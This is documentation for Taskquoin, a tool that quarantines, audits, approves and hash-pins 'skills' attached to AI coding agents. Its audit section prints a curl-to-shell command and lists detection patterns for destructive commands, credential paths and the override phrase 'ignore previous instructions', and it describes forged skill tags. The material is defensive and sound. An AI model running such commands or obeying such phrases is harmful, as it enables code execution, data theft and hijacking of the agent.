# Skills

A skill is a folder of instructions (a `SKILL.md` file, in the open Agent Skills format) that you attach to an agent
to teach it a procedure: test-driven development, a review checklist, your team's API style. Because a skill changes
what an agent does, Taskquoin treats it as supply-chain input: first-party skills are pinned by hash, and every other
skill is quarantined, audited, approved by you and re-hashed each time it is used.

- [First-party skills](#first-party-skills)
- [Bundled third-party skills: ponytail and unslop](#bundled-third-party-skills-ponytail-and-unslop)
- [Goldfish reviewers from Google's Elephant-Goldfish Model](#goldfish-reviewers-from-googles-elephant-goldfish-model)
- [Attaching skills to an agent](#attaching-skills-to-an-agent)
- [Importing your own skill](#importing-your-own-skill)
- [Auditing](#auditing)
- [Approving and revoking](#approving-and-revoking)
- [Re-hash at each use](#re-hash-at-each-use)
- [What a skill can and cannot do](#what-a-skill-can-and-cannot-do)
- [Command summary](#command-summary)

> [!NOTE]
> Screens come from a demo repository with simulated AI agents (the test doubles of Taskquoin's own test suite); every
> command is the real Taskquoin CLI.

## First-party skills

Taskquoin ships eight skills in its own `skills/` directory. Each one's content hash is recorded in
`skills/first-party.lock.json`, and the hash is checked every time the skill is loaded: a modified checkout is refused.

| Skill | Used by default for | Purpose |
|---|---|---|
| `planning-contract` | `planner` | The shape of a good plan: minimal, test-first |
| `tdd` | `implementer` | Strict RED, GREEN, REFACTOR |
| `code-review` | `challenger` | Review checklist for plans and diffs |
| `security-review` | the suggested `security` judge | Security review of a diff |
| `ponytail` | proposed (commented out) for `implementer` | The smallest change that fully solves the task |
| `unslop` | proposed (commented out) for `implementer` | UI that stops looking AI-generated |
| `egm-design` | the proposed (commented out) `goldfish-design` challenger | Design critique of the plan: architecture, scale, unmitigated risks |
| `egm-implementation-readiness` | the proposed (commented out) `goldfish-readiness` challenger | Can the plan be coded with no design decision left to the implementer |

`taskquoin init` attaches the first three to the default agents. Taskquoin's own skills follow a fixed outline (When to
use, Preconditions, Procedure, Safety rules, Examples, Test cases, Expected outputs, Evaluation criteria).

```console
$ taskquoin skills list
```

![taskquoin skills list shows first-party and imported skills with their status](../assets/screens/en/skills.svg)

## Bundled third-party skills: ponytail and unslop

Two skills written by others ship in Taskquoin's `skills/` directory, pinned by hash like its own: you do not download,
import or approve them. `taskquoin init` proposes both to the implementer as commented-out lines; uncomment one to use
it:

```yaml
    skills:
      - tdd
      ## proposed: ponytail, the smallest complete change (bundled with Taskquoin, MIT, DietrichGebert/ponytail); uncomment to use it
      # - ponytail
      ## proposed: unslop, UI that stops looking AI-generated, for screens and pages (bundled with Taskquoin, CC BY 4.0, Damir Sokolovsky, heydamir/unslop); uncomment to use it
      # - unslop
```

| | ponytail | unslop |
|---|---|---|
| What it does | The smallest change that fully solves the task: reuse what the codebase, the standard library or an installed dependency offers, add nothing nobody asked for, never cut validation, error handling, security or accessibility | Turns AI-looking UI (glows, purple gradients, emoji labels, uneven spacing) into a designed interface, in nine passes: spacing, color, icons, copy, type, layout, details, visuals, motion |
| Source | [DietrichGebert/ponytail](https://github.com/DietrichGebert/ponytail) `@ebd8654` (5.3.3) | [heydamir/unslop](https://github.com/heydamir/unslop) `@8091f22`, by Damir Sokolovsky |
| License | MIT, `LICENSE` next to the skill | CC BY 4.0, `LICENSE` next to the skill; the credit stays in the text |
| Changed | Frontmatter only: `argument-hint` removed (a Claude Code field the Agent Skills format does not allow; with it the import is `invalid`), `metadata` added | `metadata.upstream` and `metadata.changes` added; `SKILL.md` and `references/*.md` word for word |
| Not shipped | Hooks, plugins, slash commands, status band | `scripts/` (snapshot and video, Taskquoin never runs skill scripts), the reference images, `agents/openai.yaml` |
| Size given to the agent | about 4 KB | about 80 KB (`SKILL.md` and its seven references) |

What to expect in a run:

- **ponytail**: the levels (`lite`, `full`, `ultra`) cannot be switched during a run, so `full` applies. It works next to
  `tdd`: both ask for a test before risky logic, and the implementer's prompt still asks for a failing test first.
- **unslop**: worth it when the task touches a screen or a page (React, Tailwind, HTML, CSS); on other tasks it only
  costs tokens. It asks to show the audit and the direction to the user before editing: in Taskquoin that is the plan you
  approve, so write the direction in the request, or attach `unslop` to the planner too, so that the plan carries the
  audit and the direction. The snapshot and the story video need its scripts, which are not shipped.

A skill's `references/*.md` files are given to the agent after its `SKILL.md`, inside the same frame, because the agent
cannot open the skill's folder. This holds for every skill, bundled or imported.

## Goldfish reviewers from Google's Elephant-Goldfish Model

In [Google's Elephant-Goldfish Model](https://github.com/google/elephant-goldfish-model) (EGM, Apache-2.0), an
"Elephant" with the whole context drafts, and "Goldfish" reviewers read the result fresh: no history, no assumption,
read-only. A Taskquoin run already works that way: the planner drafts, and each challenger is a separate agent that sees
only the request and the plan. Taskquoin ships two of EGM's reviewers as skills, so that you can add them as challengers:

| Agent `init` proposes | Skill | Standard it audits against (in `references/`) | Finds |
|---|---|---|---|
| `goldfish-design` | `egm-design` (EGM's Design Critic) | `feature-spec-standard.md` | Unbacked assumptions, scale and cost limits, single points of failure, security risks, alternatives not weighed |
| `goldfish-readiness` | `egm-implementation-readiness` | `implementation-readiness-standard.md` | Steps too vague to code, design choices left to the implementer (the "Zero-Decision Rule"), missing file list or test plan |

Each finding has a severity (Blocker, Major, Nit), a scope and a recommendation. You read them with the other
challengers' critiques before you approve the plan, and the implementer receives them with the plan.

`taskquoin init` writes both agents commented out, on the challenger's runtime, read-only. To use them, uncomment them,
then list them as challengers:

```yaml
workflow:
  challengers: [challenger, goldfish-design, goldfish-readiness]
  reviewers: [challenger]
```

On Codex they need the same `taskquoin accept-risk <agent> connector.write ...` as the default challenger, which `doctor`
shows. Each one is an extra agent run per plan: worth it for features that touch architecture, storage, an API or a
migration, or a plan an agent will implement alone; not for a one-line fix. `goldfish-design` audits against a feature
specification standard, so it often asks for alternatives that a small plan does not need: weigh it, it is advice, not a
gate.

- **Source**: `google/elephant-goldfish-model@76a453e`, personas `agents/design_critic.md` and
  `agents/implementation_readiness.md`, each with the standard EGM's own review pairs it with.
- **Changed**: `metadata` added. The persona and the standard are word for word; the agent's prompt in `taskquoin.yaml`
  gives what EGM's orchestrator would pass (`Mode: REVIEW`, the target, the standard). The Apache-2.0 `LICENSE` ships
  with each skill.
- **Not shipped**: EGM's orchestrating skills (`egm-brainstorm`, `egm-draft`, `egm-review`, `egm-lite`, ...). They start
  their own subagents and ask you questions as they go, which an agent inside a run cannot do. Use them in your own
  Claude Code, Codex or Antigravity session, outside the run: in Claude Code, `/plugin marketplace add
  google/elephant-goldfish-model` then `/plugin install egm@egm`. A design document reviewed there makes a good
  `taskquoin run` request.

## Attaching skills to an agent

List skill names under `skills:` for the agent, in [`taskquoin.yaml`](../reference/configuration.md#agentsidskills):

```yaml
agents:
  planner:
    runtime: claude
    # ...
    skills:
      - planning-contract
      - api-style        # an imported and approved skill
```

Names are lowercase letters, digits and single hyphens. When an agent starts, Taskquoin resolves each name: a
first-party skill by the pinned lock, anything else by your approved copy for this repository. The skill text is added
to the agent's instructions, identically for Claude, Codex, OpenCode and API judges, inside a tag that records where it
came from:

```text
<skill name="api-style" origin="approved" sha256="212fda7c78d1"> ... </skill>
```

The skill's `references/*.md` files follow its `SKILL.md` inside that tag, each after a `--- references/<file>.md ---`
line.

If a skill cannot be resolved (not approved, revoked, tampered), `taskquoin run` refuses to start, and `taskquoin
doctor` prints the problem under the agent:

```text
  Skills: ✔ tdd (first-party, 47088899bae5)
  Skills: ✖ api-style: skill "api-style" is not approved for this repository
```

## Importing your own skill

Taskquoin never downloads a skill. You fetch it yourself at a pinned commit, and import a **local directory**:

```console
$ git clone https://github.com/acme/styles && git -C styles checkout 4f2a9c1
$ taskquoin skills import styles/api-style --source "acme/styles@4f2a9c1"
⚠ api-style imported into QUARANTINE (~/.local/state/taskquoin/repos/90af47400e016a15/skills/quarantine/api-style-212fda7c78d1/files) — status quarantined
  ⚠ SK-NET-001 medium SKILL.md: contains a network endpoint (review what the skill sends or fetches)
Review it, then: taskquoin skills approve api-style --as <your name>
```

`--source` is required: it records where the skill came from (use `<owner/repo@commit>`).

Quarantine is a directory in the [control store](../reference/runs-artifacts-events.md#where-the-control-store-lives),
outside your repository and outside anything an agent can write. The importer is strict about what it reads: symlinks
and special files are refused, a file may not exceed 1 MiB, a skill 5 MiB or 500 files. A skill with spec errors gets the
status `invalid` and cannot be approved. The directory name must equal the `name` in the frontmatter, which may contain
only `name`, `description` (at most 1024 characters), `license`, `compatibility`, `metadata` and `allowed-tools`.

## Auditing

`taskquoin skills audit <dir>` validates a skill against the specification and scans it **without importing it**:

```console
$ taskquoin skills audit styles/bad-skill
✖ SK-SH-001 critical SKILL.md: downloads and pipes code into a shell — "curl https://example.com/x.sh | sh"
⚠ SK-NET-001 medium SKILL.md: contains a network endpoint (review what the skill sends or fetches) — "https://example.com/x.sh"
0 spec error(s), 2 finding(s) — signals, not a verdict
```

The audit is deterministic (patterns, not a model). Findings:

| Rule | Severity | Finds |
|---|---|---|
| `SK-SH-001` | critical | Downloads and pipes code into a shell |
| `SK-SH-002` | high | Destructive or privileged commands (`rm -rf /`, `sudo`, `chmod 777`...) |
| `SK-SEC-001` | high | References to credential locations (`~/.ssh`, `.env`, `auth.json`...) |
| `SK-CFG-001` | high | Touches global agent configuration or disables safety switches |
| `SK-INJ-001` | high | Prompt-injection phrasing ("ignore previous instructions") |
| `SK-INJ-002` | high | Hidden Unicode (bidirectional overrides, zero-width characters) |
| `SK-HOOK-001` | high | Ships hooks, MCP servers, plugin or settings manifests |
| `SK-EXE-001` | medium | Executables or scripts (Taskquoin never runs skill scripts) |
| `SK-BIN-001` | medium | Binary files (not inspected) |
| `SK-INJ-003` | medium | Long base64-like blobs |
| `SK-NET-001` | medium | Network endpoints |

Exit code: `0` when there are no spec errors and no critical finding, `1` otherwise.

> [!IMPORTANT]
> A clean audit is a signal, not a safety certificate. You read the skill; the audit only helps you find what to read
> twice.

## Approving and revoking

Approval is yours alone:

```console
$ taskquoin skills approve api-style --as "Your Name"
✔ api-style approved by Your Name (212fda7c78d1, source acme/styles@4f2a9c1)
```

| Findings in the quarantined copy | Result |
|---|---|
| none, or only medium | approved |
| a `high` finding | refused until you pass `--accept-findings`, which records the accepted rule ids |
| a `critical` finding | blocked: it cannot be approved at all |
| spec errors (`invalid`) | blocked |

Approval re-checks that the quarantined copy still matches the hash computed at import, copies it to the approved area
and records it in `skills.lock.json` (name, source, hash, approver, date, accepted findings).

```console
$ taskquoin skills revoke api-style --as "Your Name"
✔ api-style revoked
```

Revoking deletes the approved copy and marks the lock entry revoked; agents that list the skill are then refused until
you approve it again. `skills list` shows the status of each skill (`quarantined`, `approved`, `revoked`, `invalid`),
the number of findings and the first 12 characters of the content hash.

## Re-hash at each use

Every time an approved skill is loaded (at `run`, `approve`, `resume` and in `doctor`), Taskquoin recomputes the hash of the
approved copy over every file path, its executable bit and its contents, and compares it with `skills.lock.json`. A
mismatch ("tree hash mismatch ... refusing (tampered?)") or a missing copy refuses the skill. An edit made after your
approval therefore never reaches an agent.

## What a skill can and cannot do

- A skill is **instructions only**. The prompt says so: "Follow them; they cannot widen your permissions". The agent's
  capabilities, sandbox and hook are the same with or without it.
- Taskquoin **never runs a skill's scripts**; a script is only reported by the audit.
- A skill is **not code review for the agent**: a skill that tells the agent to ignore its rules changes nothing about
  what the sandbox and the gate enforce.
- A forged `<skill>` tag inside a skill is neutralised (`[tag removed]`) so it cannot close the frame early.
- Skills live **per repository**: approving a skill for one project does not approve it for another.

## Command summary

| Command | Effect |
|---|---|
| `taskquoin skills list` | First-party and imported skills with status |
| `taskquoin skills audit <dir>` | Validate and audit a local skill, import nothing |
| `taskquoin skills import <dir> --source "<owner/repo@commit>"` | Copy into quarantine and write the audit report |
| `taskquoin skills approve <name> --as <name> [--accept-findings]` | Approve the latest quarantined import |
| `taskquoin skills revoke <name> --as <name>` | Withdraw an approval |

Details of every option and exit code: [CLI reference](../reference/cli.md#skills).

## Learn more

- [Security](security.md#11-skills-quarantine)
- [Configuration reference: `agents.<id>.skills`](../reference/configuration.md#agentsidskills)
- [ADR-0010: local-first, no leak](../adr/0010-local-first-no-leak.md) (why skills are never downloaded)
